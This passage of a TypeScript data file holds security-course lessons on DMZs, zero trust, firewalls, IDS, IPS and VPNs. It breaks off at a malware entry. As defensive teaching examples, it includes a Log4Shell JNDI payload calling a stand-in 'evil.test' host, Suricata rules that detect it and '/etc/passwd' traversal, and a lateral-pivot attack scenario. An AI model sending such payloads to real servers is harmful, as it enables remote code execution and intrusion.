import { CoreCSTopic } from "@/types/core-cs";

export const SEC_DEFENSE_ATTACKS_OPS_TOPICS: CoreCSTopic[] = [
  {
    id: "sec-t-netsec-malware",
    title: "Network Defense & Malware",
    moduleId: "sec-mod-defense",
    moduleTitle: "Module 3 · Network Defense & Malware",
    summary:
      "Perimeter and zero-trust network defense (Firewalls, IDS, IPS, VPNs) alongside the full malware and human-factor threat taxonomy (Viruses, Worms, Trojans, Ransomware, Spyware, Phishing, and Social Engineering).",
    concepts: [
      {
        id: "sec-network-security",
        title: "Network Security & Segmentation (DMZ & Zero Trust)",
        difficulty: "Beginner",
        estimatedReadMins: 5,
        subtopic: "Perimeter & Network Defense",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Network security protects the confidentiality, integrity, and availability of data in transit and connected infrastructure by isolating trust zones (DMZ, internal VLANs, micro-segments) and inspecting traffic across OSI Layers 2–7.",
        whyItExists:
          "On a flat network, compromising one public-facing web server lets an attacker scan and pivot directly to payroll databases, domain controllers, and backup servers.",
        howItWorks:
          "1. Zone Segmentation / DMZ: Public web servers sit in a Screened Subnet (DMZ) between an external firewall and an internal firewall, preventing direct Internet-to-DB routing.\n2. Micro-segmentation & NAC (802.1X): Authenticate endpoints before granting switch/VLAN access and restrict lateral east-west traffic.\n3. Zero Trust Architecture (ZTA): Assume breach—never trust packets merely because they originate from an internal RFC 1918 IP; verify mTLS identity and device posture on every hop.",
        keyDetails: [
          "DMZ (Demilitarized Zone) hosts public-facing services (web, mail relay, reverse proxy) and blocks direct inbound connections from the Internet to the internal database subnet.",
          "North-South traffic crosses perimeter boundaries; East-West traffic moves laterally between internal servers.",
          "Zero Trust replaces 'castle-and-moat' implicit LAN trust with explicit per-request verification."
        ],
        workedExample: {
          title: "DMZ Dual-Firewall Isolation Blocking Lateral DB Pivot",
          scenario:
            "An attacker exploits an RCE bug on public `web-dmz-01` (`10.10.1.20`) and tries `psql -h 10.20.0.50 -p 5432` to dump the HR database or SSH into `dc-01` (`10.20.0.10`).",
          expectedOutcome:
            "The internal firewall only allows `10.10.1.20 -> 10.20.0.5:443 (App API)` and drops all direct `DMZ -> 10.20.0.50:5432` and `DMZ -> 10.20.0.10:22` packets—containing the breach inside the DMZ."
        },
        visual: {
          title: "3-Zone Network Architecture with DMZ & Zero-Trust Micro-Segmentation",
          caption: "Public untrusted traffic terminates in the DMZ; internal DBs sit behind a second policy boundary.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
              { id: "inet", title: "Untrusted Internet", items: ["0.0.0.0/0", "TLS 443 only"], tone: "error" },
              { id: "dmz", title: "DMZ (Screened Subnet)", subtitle: "10.10.1.0/24", items: ["Reverse Proxy / WAF", "No DB direct route"], tone: "warn" },
              { id: "app", title: "Internal App Tier", subtitle: "10.20.1.0/24", items: ["mTLS verified", "API Microservices"], tone: "accent" },
              { id: "db", title: "Restricted Data Tier", subtitle: "10.30.0.0/24", items: ["PostgreSQL / KMS", "Allow App Tier 5432 only"], tone: "success" }
            ],
            links: [
              { from: "inet", to: "dmz", label: "FW1: 443 Allow" },
              { from: "dmz", to: "app", label: "FW2: mTLS 8443" },
              { from: "app", to: "db", label: "ACL: 5432 Only" }
            ]
          },
          components: [
            { label: "DMZ Subnet", desc: "Buffer zone isolating Internet-exposed proxies from sensitive internal subnets." },
            { label: "Internal App Tier", desc: "Accepts only authenticated mTLS calls from the DMZ proxy." },
            { label: "Restricted Data Tier", desc: "Drops any packet not originating from authorized App Tier hosts on port 5432." }
          ],
          walkthroughSteps: [
            "External users connect only to port 443 on the DMZ Reverse Proxy; all other ports are dropped at Firewall 1.",
            "The DMZ proxy forwards sanitized requests to the Internal App Tier over mTLS through Firewall 2.",
            "The Restricted Data Tier accepts connections exclusively from the Internal App Tier on port 5432, blocking direct DMZ-to-DB pivots."
          ]
        },
        examples: [
          {
            title: "Zero-Trust Kubernetes NetworkPolicy Isolating Database Pods",
            description: "Allows port 5432 ingress ONLY from pods labeled `role=api-backend`.",
            language: "text",
            code: "kind: NetworkPolicy\nmetadata: { name: db-isolation }\nspec:\n  podSelector: { matchLabels: { app: postgres } }\n  ingress:\n  - from: [{ podSelector: { matchLabels: { role: api-backend } } }]\n    ports: [{ protocol: TCP, port: 5432 }]",
            output: "Compromised frontend/DMZ pod attempting TCP 5432 -> Connection timed out (dropped)"
          }
        ],
        complexity: {
          notes: "Hardware ACLs/eBPF packet filters evaluate zone rules in O(1) TCAM/hash lookup at wire speed."
        },
        prosCons: {
          advantages: [
            "Stops lateral movement ('blast radius' containment) after an edge compromise",
            "Aligns East-West visibility with Zero Trust principles"
          ],
          disadvantages: [
            "Complex firewall rule sprawl if IP-based ACLs aren't automated via identity/labels",
            "Misconfigured egress filtering can break legitimate package updates or DNS"
          ],
          useCases: [
            "Separating PCI-DSS cardholder environments from corporate Wi-Fi",
            "Cloud VPC multi-tier subnets and service mesh mTLS"
          ]
        },
        examPoints: [
          "A **DMZ** (Screened Subnet) isolates publicly accessible servers so external attackers cannot directly reach the internal LAN/database.",
          "Zero Trust core rule: **'Never trust, always verify'**—internal IP location grants zero implicit privilege.",
          "Egress filtering is equally vital: blocking unexpected outbound shells/C2 traffic from DB servers stops exfiltration."
        ],
        relatedConceptIds: ["sec-firewalls", "sec-ids", "sec-ips", "sec-vpn"],
        quickRevision: [
          {
            id: "qr-netsec-1",
            type: "Conceptual",
            question: "What is the primary purpose of placing public web servers inside a DMZ?",
            answer: "To isolate Internet-exposed hosts so that compromising a web server does not grant direct network access to the internal LAN or database.",
            explanation: "Dual firewall policies block inbound Internet-to-Internal traffic and restrict DMZ-to-Internal communication strictly to specific proxy ports."
          },
          {
            id: "qr-netsec-2",
            type: "Comparison",
            question: "How does Zero Trust Network Architecture differ from traditional perimeter ('castle-and-moat') security?",
            answer: "Castle-and-moat trusts traffic once inside the corporate LAN/VPN; Zero Trust authenticates and authorizes every connection regardless of network location.",
            explanation: "Zero Trust assumes the internal network may already contain a compromised host and enforces per-workload mTLS and micro-segmentation."
          }
        ]
      },
      {
        id: "sec-firewalls",
        title: "Firewalls (Stateless, Stateful & Next-Gen WAF)",
        difficulty: "Beginner",
        estimatedReadMins: 6,
        subtopic: "Perimeter & Network Defense",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "A firewall is a network security enforcement point that inspects inbound and outbound packets against an ordered rule set (implicit deny at bottom) to permit or block traffic across trust boundaries.",
        whyItExists:
          "Hosts run dozens of sockets and services; without policy filtering at L3/L4/L7, attackers scan open admin ports (SSH, RDP, SMB) or exploit malformed HTTP application payloads directly.",
        howItWorks:
          "1. **Packet-Filtering (Stateless, L3/L4)**: Evaluates each packet independently on 5-tuple `(SrcIP, DstIP, SrcPort, DstPort, Proto)`; cannot tell if an inbound TCP ACK belongs to a real outbound request.\n2. **Stateful Inspection (L3/L4)**: Maintains a State Table tracking active TCP/UDP sessions (`ESTABLISHED, RELATED`), automatically allowing return replies while blocking unsolicited inbound SYNs.\n3. **Application / Next-Gen Firewall (NGFW / WAF, L7)**: Deep-inspects HTTP/TLS payloads, URL paths, and user/app identity (`app=slack` vs raw port 443) to block SQLi, XSS, and C2 domains.",
        keyDetails: [
          "Rules are evaluated **top-down (first match wins)** with an **Implicit Deny Any-Any** at the bottom.",
          "Stateless ACLs require explicit ephemeral return-port rules (`>1023`), opening holes that spoofed ACK scans abuse; Stateful firewalls close that gap.",
          "Host-based firewalls (`nftables`/`ufw`, Windows Defender Firewall) protect individual endpoints even on the same subnet."
        ],
        workedExample: {
          title: "Top-Down Rule Evaluation & Implicit Deny on Edge Firewall",
          scenario:
            "Firewall rules: `1: ALLOW TCP Any -> 10.10.1.10:443`, `2: ALLOW TCP 203.0.113.5 -> 10.10.1.10:22`, `3: DENY ALL`.",
          expectedOutcome:
            "Packet `(src=198.51.100.9, dst=10.10.1.10:22)` skips Rule 1 (port 22 != 443), skips Rule 2 (src IP mismatch), hits Rule 3 (`DENY ALL`) and is dropped silently. Only `203.0.113.5` reaches SSH."
        },
        visual: {
          title: "Stateful Firewall Connection Table & Top-Down Rules",
          caption: "Established outbound flows pass automatically; unsolicited inbound traffic hits top-down rules + implicit deny.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
              { id: "pkt", title: "Incoming Packet", items: ["Src: 198.51.100.9:51234", "Dst: 10.10.1.10:22 (SYN)"], tone: "accent" },
              { id: "state", title: "State Table Check", subtitle: "ESTABLISHED?", items: ["Lookup 5-tuple hash", "Not found -> Check Rules"], tone: "neutral" },
              { id: "rules", title: "Ordered ACL Rules", items: ["1. Allow *:443 (No)", "2. Allow 203.0.113.5:22 (No)", "3. Implicit DENY ANY (Match!)"], tone: "warn" },
              { id: "drop", title: "DROP + Log", items: ["Packet discarded", "Zero port leak"], tone: "error" }
            ],
            links: [
              { from: "pkt", to: "state", label: "5-tuple" },
              { from: "state", to: "rules", label: "New Flow" },
              { from: "rules", to: "drop", label: "Rule 3 Hit" }
            ]
          },
          components: [
            { label: "State Table", desc: "Tracks active TCP/UDP sessions so legitimate return traffic passes without opening wide ephemeral ports." },
            { label: "Ordered Rules", desc: "First matching rule executes; misordering a broad ALLOW above a DENY overrides the DENY." },
            { label: "Implicit Deny", desc: "Fail-safe default rejecting anything not explicitly permitted." }
          ],
          walkthroughSteps: [
            "An inbound TCP SYN arrives destined for `10.10.1.10:22` from `198.51.100.9`.",
            "The Stateful Inspection engine checks the State Table; no matching `ESTABLISHED` session exists.",
            "The packet walks the rule table top-down, misses Rules 1 and 2, and is dropped by the bottom Implicit Deny."
          ]
        },
        examples: [
          {
            title: "Linux `ufw` Stateful Host Firewall Rules",
            description: "Default-deny incoming policy allowing only HTTPS and admin SSH from a jump IP.",
            language: "bash",
            code: "ufw default deny incoming\nufw default allow outgoing\nufw allow 443/tcp\nufw allow from 203.0.113.5 to any port 22 proto tcp\nufw enable",
            output: "Firewall is active and enabled on system startup"
          }
        ],
        comparisonTable: {
          title: "Stateless vs Stateful vs Application Firewall (WAF/NGFW)",
          headers: ["Type", "OSI Layer", "Tracks Sessions?", "Can Inspect HTTP/SQLi?"],
          rows: [
            ["Stateless Packet Filter", "L3–L4", "No (per-packet)", "No"],
            ["Stateful Inspection", "L3–L4", "Yes (State Table)", "No"],
            ["NGFW / WAF", "L3–L7", "Yes", "Yes (Deep Packet / HTTP L7)"]
          ]
        },
        complexity: {
          notes: "Stateful hash lookup is O(1) per packet; L7 regex/DPI scanning scales O(payload_len)."
        },
        prosCons: {
          advantages: [
            "Enforces clear port, IP, and protocol boundaries across trust zones",
            "WAFs block common L7 attacks (SQLi, XSS) before they reach vulnerable app parsers"
          ],
          disadvantages: [
            "L3/L4 firewalls cannot stop attacks disguised inside allowed port 443 HTTPS traffic",
            "Rule misordering or overly broad `ALLOW ANY` rules silently undermine protection"
          ],
          useCases: [
            "Cloud Security Groups (stateful) vs VPC NACLs (stateless)",
            "Web Application Firewalls (Cloudflare, AWS WAF) protecting APIs"
          ]
        },
        examPoints: [
          "Firewall rules are evaluated **top-to-bottom (first match wins)** and end with an **Implicit Deny**.",
          "Stateful firewalls track connection state (`SYN -> ESTABLISHED`) so return packets don't need static inbound high-port openings; Stateless firewalls inspect each packet in isolation.",
          "Standard L3/L4 firewalls CANNOT inspect encrypted TLS HTTP payloads or detect SQL injection—an L7 WAF/TLS-proxy is required."
        ],
        relatedConceptIds: ["sec-network-security", "sec-ids", "sec-ips"],
        quickRevision: [
          {
            id: "qr-fw-1",
            type: "Comparison",
            question: "Why is a Stateful firewall safer than a Stateless packet filter for TCP web browsing?",
            answer: "A Stateful firewall tracks outbound TCP connections and only admits matching return packets, whereas a Stateless filter must statically open all inbound ephemeral ports (`1024–65535`).",
            explanation: "Stateless ACLs cannot tell whether an inbound `ACK` packet is a legitimate reply or an attacker's ACK firewall probe."
          },
          {
            id: "qr-fw-2",
            type: "Scenario",
            question: "Rule 1 is `ALLOW ANY -> ANY:ANY` and Rule 2 is `DENY ANY -> 10.0.0.5:22`. Can attackers reach SSH on `10.0.0.5:22`?",
            answer: "Yes—because firewalls evaluate rules top-down (first match wins).",
            explanation: "Traffic matches Rule 1 immediately and never reaches Rule 2; specific `DENY` rules must precede broad `ALLOW` rules."
          }
        ]
      },
      {
        id: "sec-ids",
        title: "Intrusion Detection System (IDS)",
        difficulty: "Intermediate",
        estimatedReadMins: 5,
        subtopic: "Perimeter & Network Defense",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "An Intrusion Detection System (IDS) is a passive monitoring sensor (network-based NIDS or host-based HIDS) that analyzes mirrored packets or OS logs to detect and alert on malicious signatures or anomalous behavior without blocking traffic inline.",
        whyItExists:
          "Firewalls allow port 80/443 and internal traffic by policy; an IDS spots attacks riding inside allowed channels—such as port scans, malware beaconing, or suspicious `/etc/passwd` modifications—so SOC analysts can investigate.",
        howItWorks:
          "1. **Placement (Out-of-Band)**: NIDS attaches to a switch **SPAN / Mirror Port** or network TAP receiving a copy of packets—zero latency added to production traffic.\n2. **Signature-Based Detection**: Matches packet payloads against known IOC/exploit patterns (Snort/Suricata rules, e.g., EternalBlue SMB shellcode)—near-zero false positives, misses zero-days.\n3. **Anomaly / Behavioral Detection**: Learns baseline CPU/bandwidth/flow norms and alerts on statistical deviations—can catch zero-days, higher false positive rate.",
        keyDetails: [
          "IDS is **passive / out-of-band**: it ALERTS (`log -> SIEM`), it does NOT drop packets inline (unlike IPS).",
          "NIDS (Snort, Suricata, Zeek) watches wire traffic; HIDS (OSSEC, Wazuh, auditd) monitors host file integrity, processes, and syscalls.",
          "False Positive = benign traffic flagged as attack (alert fatigue); False Negative = real attack missed completely (most dangerous)."
        ],
        workedExample: {
          title: "Out-of-Band NIDS Detecting an Nmap SYN Scan via SPAN Port",
          scenario:
            "An internal compromised laptop sweeps `10.20.0.0/24` with TCP SYN probes across ports 22, 80, 443, 3389, 5432.",
          expectedOutcome:
            "The switch mirrors all frames to Suricata NIDS. Suricata matches threshold signature `ET SCAN Nmap Scripting Engine` and fires a SIEM alert within 1 second—without slowing down legitimate user packets."
        },
        visual: {
          title: "Out-of-Band Passive NIDS Deployment via Network TAP / SPAN",
          caption: "IDS receives a mirrored packet copy; production traffic flows uninterrupted.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
              { id: "sw", title: "Core Switch / TAP", subtitle: "Inline Data Path", items: ["Forwards live packets", "Mirrors copy to SPAN"], tone: "accent" },
              { id: "srv", title: "App Servers", items: ["Zero added latency", "Traffic never blocked"], tone: "success" },
              { id: "ids", title: "NIDS Sensor (Suricata)", subtitle: "Out-of-Band Passive", items: ["Signature + Anomaly rules", "Matches exploit / scan"], tone: "warn" },
              { id: "siem", title: "SOC / SIEM Alert", items: ["Logs alert + PCAP", "Human/SOAR triage"], tone: "neutral" }
            ],
            links: [
              { from: "sw", to: "srv", label: "Live Wire Traffic" },
              { from: "sw", to: "ids", label: "SPAN Mirror Copy" },
              { from: "ids", to: "siem", label: "Alert Only (No Drop)" }
            ]
          },
          components: [
            { label: "Switch SPAN / TAP", desc: "Duplicates frames non-intrusively so a crashed IDS never takes down the network." },
            { label: "NIDS Engine", desc: "Compares packet streams against signature rules and anomaly baselines." },
            { label: "SOC / SIEM", desc: "Correlates IDS alerts with host logs for incident response." }
          ],
          walkthroughSteps: [
            "Live packets traverse the Core Switch directly to App Servers with zero inline inspection delay.",
            "Simultaneously, the Switch SPAN port copies every packet to the out-of-band NIDS sensor.",
            "When an exploit signature triggers, the NIDS logs an alert to the SIEM; it does not drop the live packet."
          ]
        },
        examples: [
          {
            title: "Suricata / Snort IDS Signature Rule",
            description: "Alerting when an HTTP request URI contains a classic path-traversal attempt.",
            language: "text",
            code: "alert http any any -> $HOME_NET any (msg:\"Path Traversal /etc/passwd Attempt\"; flow:to_server,established; http.uri; content:\"/etc/passwd\"; sid:1000042; rev:1;)",
            output: "[**] [1:1000042:1] Path Traversal /etc/passwd Attempt [**] Src: 198.51.100.77 -> Dst: 10.10.1.20"
          }
        ],
        complexity: {
          notes: "Multi-pattern Aho-Corasick string matching scans signatures in O(n) packet bytes regardless of rule count."
        },
        prosCons: {
          advantages: [
            "Zero single-point-of-failure risk: if the IDS crashes, network traffic continues flowing",
            "Provides deep forensic visibility and zero false-positive outages"
          ],
          disadvantages: [
            "Detective only—cannot stop fast automated worms or ransomware from landing",
            "Blind to encrypted TLS payloads unless paired with TLS inspection or HIDS"
          ],
          useCases: [
            "SOC visibility on internal VLANs and critical server trunks",
            "File Integrity Monitoring (HIDS) for compliance (PCI-DSS)"
          ]
        },
        examPoints: [
          "IDS is **passive / out-of-band (detect & alert)**; IPS is **inline (detect & block)**.",
          "Signature-based detection catches known attacks cleanly but misses zero-days; Anomaly-based catches novel threats but yields more false positives.",
          "False Negative (missed real attack) is far more dangerous than False Positive (false alarm)."
        ],
        relatedConceptIds: ["sec-ips", "sec-firewalls", "sec-network-security"],
        quickRevision: [
          {
            id: "qr-ids-1",
            type: "Comparison",
            question: "Why is Signature-based IDS ineffective against a brand-new Zero-Day exploit?",
            answer: "Because signature rules require a known byte pattern or IOC published after an attack is discovered.",
            explanation: "Anomaly-based or heuristic detection is needed to flag previously unseen behaviors."
          },
          {
            id: "qr-ids-2",
            type: "Conceptual",
            question: "What happens to production network traffic if an out-of-band NIDS sensor loses power?",
            answer: "Production traffic keeps flowing unaffected.",
            explanation: "Because an out-of-band IDS listens passively on a SPAN/TAP copy rather than sitting inline, its failure causes zero downtime."
          }
        ]
      },
      {
        id: "sec-ips",
        title: "Intrusion Prevention System (IPS)",
        difficulty: "Intermediate",
        estimatedReadMins: 5,
        subtopic: "Perimeter & Network Defense",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "An Intrusion Prevention System (IPS) is an active **inline** security appliance placed directly in the traffic path that inspects packets in real time and automatically drops malicious flows, resets TCP sessions, or quarantines offending sources.",
        whyItExists:
          "An IDS alert wakes up an analyst minutes after an exploit succeeds—far too slow for automated worms, Log4j RCE payloads, or ransomware spreading across subnets in milliseconds.",
        howItWorks:
          "1. **Inline Placement**: Every packet passes *through* the IPS (fail-open hardware bypass optional vs fail-closed).\n2. **Deep Inspection**: Reassembles TCP streams and parses L7 protocols (HTTP, SMB, DNS) against exploit signatures and behavioral rules.\n3. **Active Enforcement**: On match, IPS immediately drops the packet, injects TCP `RST` packets, or updates dynamic firewall blocklists—acting as a real-time virtual patch.",
        keyDetails: [
          "IPS sits **inline** in the forwarding path; a false positive on IPS actively drops legitimate business traffic!",
          "Virtual Patching: IPS blocks exploit payloads targeting an unpatched CVE until maintenance windows allow code patching.",
          "Fail-Closed stops traffic if IPS dies (high security, outage risk); Fail-Open passes traffic unfiltered via hardware bypass (high availability)."
        ],
        workedExample: {
          title: "Inline IPS Dropping a Log4Shell JNDI Exploit Payload",
          scenario:
            "Attacker sends `GET / HTTP/1.1` with header `User-Agent: ${jndi:ldap://evil.test/a}` toward an unpatched Java server.",
          expectedOutcome:
            "The inline IPS reassembles the HTTP header, matches signature `CVE-2021-44228 JNDI Lookup`, immediately **drops** the packet and resets the TCP socket before the Java parser ever sees `${jndi:...}`."
        },
        visual: {
          title: "Inline IPS Active Drop Path vs IDS Passive Copy",
          caption: "Every packet must pass through the IPS engine before reaching the protected server.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
              { id: "atk", title: "Attacker Packet", items: ["HTTP User-Agent:", "${jndi:ldap://evil}"], tone: "error" },
              { id: "ips", title: "Inline IPS Engine", subtitle: "In Forwarding Path", items: ["Reassemble stream", "Match CVE-2021-44228", "Action: DROP + RST"], tone: "warn" },
              { id: "app", title: "Java App Server", items: ["Never receives payload", "Protected via virtual patch"], tone: "success" }
            ],
            links: [
              { from: "atk", to: "ips", label: "Inline Flow" },
              { from: "ips", to: "app", label: "Clean Traffic Only (Exploit Dropped)" }
            ]
          },
          components: [
            { label: "Inline Forwarding Path", desc: "All packets traverse the IPS prior to reaching destination servers." },
            { label: "Active Drop / RST", desc: "Prevents malicious payloads from executing rather than merely logging them." },
            { label: "Protected Server", desc: "Shielded from known CVEs even before vendor patches are applied." }
          ],
          walkthroughSteps: [
            "Attacker transmits an HTTP request containing `${jndi:ldap://evil}` directly toward the web server.",
            "Because the IPS sits inline, it buffers and inspects the HTTP headers before forwarding.",
            "Matching the Log4Shell signature, the IPS drops the packet and sends a TCP RST, keeping the server untouched."
          ]
        },
        examples: [
          {
            title: "Suricata IPS Drop Rule (Inline Mode)",
            description: "Changing `alert` to `drop` instructs Suricata in NFQUEUE/AF_PACKET inline mode to discard the packet.",
            language: "text",
            code: "drop http any any -> $HOME_NET any (msg:\"Block Log4Shell JNDI Payload\"; flow:to_server,established; content:\"${jndi:\"; nocase; sid:2034649; rev:2;)",
            output: "[Drop] Packet dropped inline before reaching destination socket"
          }
        ],
        comparisonTable: {
          title: "Firewall vs IDS vs IPS",
          headers: ["Control", "Placement", "Primary Basis", "Action on Threat"],
          rows: [
            ["Stateful Firewall", "Inline", "IP, Port, Protocol, State", "Permit / Deny by policy"],
            ["IDS (NIDS/HIDS)", "Out-of-Band (SPAN/Agent)", "Signatures & Anomalies", "Alert & Log only"],
            ["IPS (NIPS/HIPS)", "Inline", "Deep Payload Signatures & Behavior", "Drop, Reset, Quarantine + Alert"]
          ]
        },
        complexity: {
          notes: "Adds sub-millisecond inline forwarding latency; throughput scales with hardware NIC bypass and parallel flow pinning."
        },
        prosCons: {
          advantages: [
            "Stops active exploits, worms, and scans in real time without human delay",
            "Provides emergency virtual patching for unpatched legacy servers"
          ],
          disadvantages: [
            "False positives break legitimate customer traffic inline",
            "Inline bottleneck or power failure can cause network outage unless configured with bypass"
          ],
          useCases: [
            "Enterprise perimeter behind edge firewall / WAF",
            "Protecting unpatchable OT/legacy systems via virtual patching"
          ]
        },
        examPoints: [
          "Key difference: **IDS = Passive / Alert only (SPAN port)**; **IPS = Inline / Drop & Block**.",
          "IPS false positives cause immediate **Availability** outages for legitimate users, so rules are often tuned in IDS ('detect') mode before enabling IPS ('drop') mode.",
          "Virtual patching via IPS mitigates risk temporarily—it does not replace patching the underlying vulnerable software."
        ],
        relatedConceptIds: ["sec-ids", "sec-firewalls", "sec-network-security"],
        quickRevision: [
          {
            id: "qr-ips-1",
            type: "Comparison",
            question: "What is the fundamental architectural difference between an IDS and an IPS?",
            answer: "An IDS sits out-of-band on a mirrored copy and only alerts; an IPS sits inline and actively drops malicious packets.",
            explanation: "Because an IPS sits inline, it can block exploits in real time—at the risk of dropping legitimate traffic if false positives occur."
          },
          {
            id: "qr-ips-2",
            type: "Scenario",
            question: "A legacy medical scanner runs an unpatchable SMBv1 vulnerability. Which network control blocks EternalBlue packets before they reach it?",
            answer: "An inline Intrusion Prevention System (IPS) configured for virtual patching.",
            explanation: "The IPS inspects SMB payloads inline and drops EternalBlue exploit traffic while allowing valid medical transfers."
          }
        ]
      },
      {
        id: "sec-vpn",
        title: "VPN (Virtual Private Network — IPsec & WireGuard/TLS)",
        difficulty: "Intermediate",
        estimatedReadMins: 6,
        subtopic: "Perimeter & Network Defense",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "A Virtual Private Network (VPN) creates an encrypted, authenticated virtual tunnel across an untrusted public network (like the Internet), allowing remote endpoints or branch offices to exchange private packets confidentially and tamper-free.",
        whyItExists:
          "Remote employees on airport Wi-Fi and branch offices separated across ISP backbones cannot safely send plaintext internal traffic (`10.0.0.0/8`) over public routers.",
        howItWorks:
          "1. **Tunnel Establishment**: Authenticate both peers (IKEv2 certificates / Noise handshake in WireGuard / TLS certs in OpenVPN) and derive ephemeral symmetric session keys.\n2. **Encapsulation (Tunnel Mode)**: Wrap the entire original private IP packet `[Src: 10.1.0.5 | Dst: 10.2.0.9 | Payload]` inside an encrypted payload with a new outer public IP header `[Src: 198.51.100.2 | Dst: 203.0.113.8]`.\n3. **IPsec Modes**: Transport Mode encrypts only the IP payload (host-to-host); **Tunnel Mode** encrypts the entire original IP packet + header (gateway-to-gateway VPNs).\n4. **Split vs Full Tunnel**: Full routes all traffic (including YouTube) through corporate HQ; Split sends only `10.0.0.0/8` through the VPN.",
        keyDetails: [
          "IPsec **ESP (Encapsulating Security Payload)** provides encryption + integrity + authentication; **AH (Authentication Header)** provides integrity/authentication ONLY (no encryption!).",
          "WireGuard uses ~4,000 lines of modern crypto (ChaCha20-Poly1305, Curve25519, BLAKE2s) over UDP, drastically faster than legacy IPsec/OpenVPN.",
          "Full-tunnel VPN prevents split-tunnel exposure on untrusted Wi-Fi, while Split-tunnel saves corporate bandwidth."
        ],
        workedExample: {
          title: "IPsec ESP Tunnel-Mode Packet Encapsulation",
          scenario:
            "Branch A host `10.1.0.5` sends an internal database packet to Branch B host `10.2.0.9` across the public Internet.",
          expectedOutcome:
            "Branch A VPN gateway (`198.51.100.2`) encrypts the entire inner IP packet (`10.1.0.5 -> 10.2.0.9`), prepends outer public IP header (`198.51.100.2 -> 203.0.113.8`) + ESP header + AEAD trailer. Public ISPs only see gateway IPs, never `10.1.0.5` or `10.2.0.9`."
        },
        visual: {
          title: "IPsec ESP Tunnel Mode Packet Encapsulation",
          caption: "Original private IP header and payload are completely encrypted inside an outer public IP header.",
          spec: {
            kind: "state-steps",
            steps: [
              {
                stepTitle: "1. Original Internal IP Packet",
                statusNote: "Cannot route on public Internet",
                cells: [
                  { label: "Inner IP (10.1.0.5 -> 10.2.0.9)", highlight: "accent" },
                  { label: "TCP / App Data", highlight: "warn" }
                ]
              },
              {
                stepTitle: "2. ESP Tunnel Encapsulation + AEAD Encrypt",
                statusNote: "Entire inner IP packet encrypted & authenticated",
                cells: [
                  { label: "Outer Public IP (198.51.100.2 -> 203.0.113.8)", highlight: "success" },
                  { label: "ESP Hdr", highlight: "accent" },
                  { label: "Encrypted [Inner IP + Payload]", highlight: "success" },
                  { label: "ESP Auth Tag", highlight: "success" }
                ]
              },
              {
                stepTitle: "3. Branch B Gateway Decapsulation",
                statusNote: "Verifies tag, decrypts, forwards to 10.2.0.9",
                cells: [
                  { label: "Inner IP (10.1.0.5 -> 10.2.0.9)", highlight: "accent" },
                  { label: "TCP / App Data", highlight: "success" }
                ]
              }
            ]
          },
          components: [
            { label: "Outer Public IP", desc: "Routed across public ISPs between VPN gateways; hides internal RFC 1918 addresses." },
            { label: "ESP Encryption + Tag", desc: "Protects confidentiality and integrity of the entire encapsulated inner packet." },
            { label: "Decapsulation", desc: "Receiving gateway authenticates ESP tag, strips outer header, and routes inner packet on LAN." }
          ],
          walkthroughSteps: [
            "Host `10.1.0.5` emits a normal private IP packet destined for `10.2.0.9`.",
            "Gateway A encrypts the entire inner IP packet under IPsec ESP Tunnel Mode and wraps it with public outer IPs.",
            "Gateway B verifies the ESP authentication tag, decrypts the inner packet, and delivers it natively to `10.2.0.9`."
          ]
        },
        examples: [
          {
            title: "Minimal WireGuard Peer Tunnel Configuration",
            description: "Cryptokey routing maps allowed internal subnets directly to peer public keys.",
            language: "text",
            code: "[Interface]\nPrivateKey = <client_priv>\nAddress = 10.8.0.2/24\n\n[Peer]\nPublicKey = <corp_gw_pub>\nEndpoint = vpn.corp.example:51820\nAllowedIPs = 10.0.0.0/8   # Split tunnel for internal LAN",
            output: "Encrypts 10.0.0.0/8 traffic over UDP 51820 using ChaCha20-Poly1305"
          }
        ],
        comparisonTable: {
          title: "IPsec Tunnel vs Transport & TLS VPN vs WireGuard",
          headers: ["Protocol", "Layer / Transport", "Encrypts Inner IP Hdr?", "Typical Use"],
          rows: [
            ["IPsec Transport", "L3", "No (Payload only)", "Host-to-host encryption"],
            ["IPsec Tunnel (ESP)", "L3", "Yes (Full inner packet)", "Site-to-site gateway VPN"],
            ["SSL/TLS VPN (OpenVPN)", "TCP/UDP 443", "Yes", "Remote access traversing strict NAT/firewalls"],
            ["WireGuard", "UDP", "Yes", "High-speed modern site & client VPN"]
          ]
        },
        complexity: {
          notes: "Adds ~24–60 bytes encapsulation overhead per packet (reducing path MTU slightly, e.g., 1420 bytes)."
        },
        prosCons: {
          advantages: [
            "Protects all traffic across untrusted public Wi-Fi and ISP links",
            "Hides internal network topology in Tunnel Mode"
          ],
          disadvantages: [
            "Consumer 'privacy VPNs' do NOT stop malware, phishing, or browser fingerprinting",
            "Legacy VPN concentrators give broad LAN reach once connected (why ZTNA is replacing flat VPNs)"
          ],
          useCases: [
            "Site-to-site branch office / AWS VPC interconnection",
            "Remote engineer access to private staging/production subnets"
          ]
        },
        examPoints: [
          "IPsec **ESP** provides encryption + authentication + integrity; IPsec **AH** does NOT encrypt (authenticity/integrity only).",
          "**Tunnel Mode** encrypts the original IP header + payload (gateway-to-gateway); **Transport Mode** encrypts only the payload (host-to-host).",
          "Split tunneling sends only corporate subnets via VPN; Full tunneling sends 100% of traffic (`0.0.0.0/0`) through the VPN."
        ],
        relatedConceptIds: ["sec-network-security", "sec-ssl-tls", "sec-mitm"],
        quickRevision: [
          {
            id: "qr-vpn-1",
            type: "Comparison",
            question: "What is the key difference between IPsec AH (Authentication Header) and IPsec ESP?",
            answer: "ESP provides encryption (confidentiality) plus integrity/authentication; AH provides integrity/authentication ONLY with no encryption.",
            explanation: "Because AH leaves payloads readable in plaintext and breaks behind NAT, modern VPNs use ESP almost exclusively."
          },
          {
            id: "qr-vpn-2",
            type: "Technical",
            question: "Which IPsec mode must be used for a site-to-site VPN connecting two private RFC 1918 networks over the Internet?",
            answer: "Tunnel Mode.",
            explanation: "Tunnel Mode encapsulates and encrypts the private inner IP header (`10.x -> 10.y`) inside a routable outer public IP header."
          }
        ]
      },
      {
        id: "sec-malware",
        title: "Malware Taxonomy & Infection Lifecycle",
        difficulty: "Beginner",
        estimatedReadMins: 5,
